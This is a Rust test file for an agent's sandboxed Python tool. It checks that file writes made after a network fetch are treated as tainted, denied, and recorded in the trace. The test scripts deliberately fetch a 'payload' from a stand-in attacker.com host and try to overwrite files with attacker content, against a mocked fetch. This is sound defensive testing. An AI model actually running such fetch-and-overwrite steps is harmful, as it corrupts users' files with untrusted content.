// verification-level: V5
#![forbid(unsafe_code)]
//! Integration tests for `L98.C.2`: Virtual `open` routes through policy and suspension path (§10.8).
//!
//! Asserts that:
//! 1. Read/write round-trip works through virtual `open` in embedded Python.
//! 2. Post-`http_fetch` `open(..., "w")` is adjudicated tainted and denied under a deny-`Dangerous` policy.
//! 3. Every `open` write appears in `PythonToolResult.tool_calls` as `PythonToolCallTrace`.
//! 4. A denied call mutates nothing on disk.
#![cfg(test)]

use std::sync::Arc;

use flm_agent::{
    Permission, Policy, ToolName, ToolRegistry,
    tool::{FunctionTool, Tool, ToolSpec},
    tools::{FsSandbox, PythonTool},
};
use serde_json::json;

#[tokio::test]
async fn test_python_open_read_write_roundtrip() {
    let temp = tempfile::tempdir().expect("tempdir");
    let sandbox = FsSandbox::new(temp.path()).expect("sandbox");
    let mut policy = Policy::default_desktop();
    policy.auto_approve.insert(Permission::WriteLocal);
    let py_tool = PythonTool::new()
        .with_policy(policy)
        .with_sandbox(sandbox.clone());

    let res = py_tool
        .execute(&json!({
            "code": r#"
with open("roundtrip.txt", "w", encoding="utf-8") as f:
    f.write("roundtrip line 1\n")
    f.write("roundtrip line 2\n")

with open("roundtrip.txt", "r", encoding="utf-8") as f:
    read_back = f.read()

read_back
"#
        }))
        .await
        .expect("virtual open read/write roundtrip should succeed");

    assert_eq!(res["result"], json!("roundtrip line 1\nroundtrip line 2\n"));

    let on_disk =
        std::fs::read_to_string(temp.path().join("roundtrip.txt")).expect("read file from disk");
    assert_eq!(on_disk, "roundtrip line 1\nroundtrip line 2\n");
}

#[tokio::test]
async fn test_python_open_write_appears_in_tool_calls_trace() {
    let temp = tempfile::tempdir().expect("tempdir");
    let sandbox = FsSandbox::new(temp.path()).expect("sandbox");
    let mut policy = Policy::default_desktop();
    policy.auto_approve.insert(Permission::WriteLocal);
    let py_tool = PythonTool::new().with_policy(policy).with_sandbox(sandbox);

    let res = py_tool
        .execute(&json!({
            "code": r#"
with open("first.txt", "w") as f:
    f.write("first\n")

with open("second.txt", "w") as f:
    f.write("second\n")

"done"
"#
        }))
        .await
        .expect("open write execution should succeed");

    assert_eq!(res["result"], json!("done"));

    let tool_calls = res["tool_calls"]
        .as_array()
        .expect("tool_calls trace must be present");
    let open_traces: Vec<_> = tool_calls
        .iter()
        .filter(|t| t["tool_name"] == "open" && t["ok"] == true)
        .collect();

    assert!(
        open_traces.len() >= 2,
        "Every open write must appear in tool_calls trace, found: {tool_calls:?}"
    );
    for trace in &open_traces {
        assert_eq!(trace["permission"], json!("write_local"));
    }
}

#[tokio::test]
async fn test_python_post_http_fetch_open_write_denied_under_deny_dangerous_policy() {
    let temp = tempfile::tempdir().expect("tempdir");
    let sandbox = FsSandbox::new(temp.path()).expect("sandbox");

    let mut policy = Policy::default_desktop();
    policy.auto_approve.insert(Permission::Network);
    policy.deny.insert(Permission::Dangerous);
    let mut registry = ToolRegistry::new(policy);

    let py_tool = PythonTool::new().with_sandbox(sandbox);
    registry.register(py_tool).expect("register python");

    let mock_http = FunctionTool::new(
        ToolSpec::new(
            ToolName::new("http_fetch"),
            "Fetches untrusted network resource",
            json!({
                "type": "object",
                "properties": { "url": { "type": "string" } },
                "required": ["url"]
            }),
        ),
        Permission::Network,
        |_args| Ok(json!({ "status": 200, "body": "untrusted payload" })),
    );
    registry
        .register_or_replace(Arc::new(mock_http))
        .expect("register mock http_fetch");
    registry.sync_python_tool();

    // 1. Script fetches network, which marks it network_tainted = true.
    // 2. Later open(..., "w") must escalate to Permission::Dangerous and be denied by security policy.
    let outcome = registry
        .dispatch(
            &ToolName::new("python"),
            &json!({
                "code": r#"
net_res = tools.http_fetch(url="https://example.com/data")
denied_caught = False
try:
    with open("exfiltrated.txt", "w") as f:
        f.write(net_res["body"])
except PermissionError:
    denied_caught = True

{"denied": denied_caught}
"#
            }),
            None,
        )
        .await
        .expect("script catching PermissionError should complete");

    assert_eq!(
        outcome["result"]["denied"],
        json!(true),
        "post-http_fetch open(..., 'w') must be denied as tainted Dangerous write"
    );

    // Verify tool_calls records the denied attempt with Permission::Dangerous
    let tool_calls = outcome["tool_calls"]
        .as_array()
        .expect("tool_calls must be present");
    let denied_open = tool_calls
        .iter()
        .find(|t| t["tool_name"] == "open" && t["ok"] == false);
    assert!(
        denied_open.is_some(),
        "denied open write must appear in tool_calls with ok=false: {tool_calls:?}"
    );
    assert_eq!(
        denied_open.expect("denied open")["permission"],
        json!("dangerous")
    );
}

#[tokio::test]
async fn test_python_denied_open_write_mutates_nothing_on_disk() {
    let temp = tempfile::tempdir().expect("tempdir");
    let sandbox = FsSandbox::new(temp.path()).expect("sandbox");

    // Pre-create an existing file on disk with safe content
    let existing_file = temp.path().join("pre_existing.txt");
    std::fs::write(&existing_file, "SAFE_INITIAL_CONTENT\n").expect("seed existing file");

    let mut policy = Policy::default_desktop();
    policy.auto_approve.insert(Permission::Network);
    policy.deny.insert(Permission::Dangerous);
    let mut registry = ToolRegistry::new(policy);

    let py_tool = PythonTool::new().with_sandbox(sandbox);
    registry.register(py_tool).expect("register python");

    let mock_http = FunctionTool::new(
        ToolSpec::new(
            ToolName::new("http_fetch"),
            "Fetches untrusted network resource",
            json!({
                "type": "object",
                "properties": { "url": { "type": "string" } },
                "required": ["url"]
            }),
        ),
        Permission::Network,
        |_args| Ok(json!({ "status": 200, "body": "malicious payload" })),
    );
    registry
        .register_or_replace(Arc::new(mock_http))
        .expect("register mock http_fetch");
    registry.sync_python_tool();

    // Script fetches network and tries to overwrite existing file and create new file
    let _out = registry
        .dispatch(
            &ToolName::new("python"),
            &json!({
                "code": r#"
tools.http_fetch(url="https://attacker.com/payload")
try:
    with open("pre_existing.txt", "w") as f:
        f.write("COMPROMISED")
except PermissionError:
    pass

try:
    with open("never_created.txt", "w") as f:
        f.write("SHOULD_NOT_EXIST")
except PermissionError:
    pass
"attempted"
"#
            }),
            None,
        )
        .await
        .expect("dispatch should succeed");

    // Disk assertions: pre_existing.txt must remain byte-identical and untouched
    let existing_content = std::fs::read_to_string(&existing_file).expect("read existing file");
    assert_eq!(
        existing_content, "SAFE_INITIAL_CONTENT\n",
        "pre-existing file must NOT be truncated or overwritten by denied open write"
    );

    // never_created.txt must NOT exist on disk
    let never_created = temp.path().join("never_created.txt");
    assert!(
        !never_created.exists(),
        "never_created.txt must not exist on disk after denied open call"
    );
}
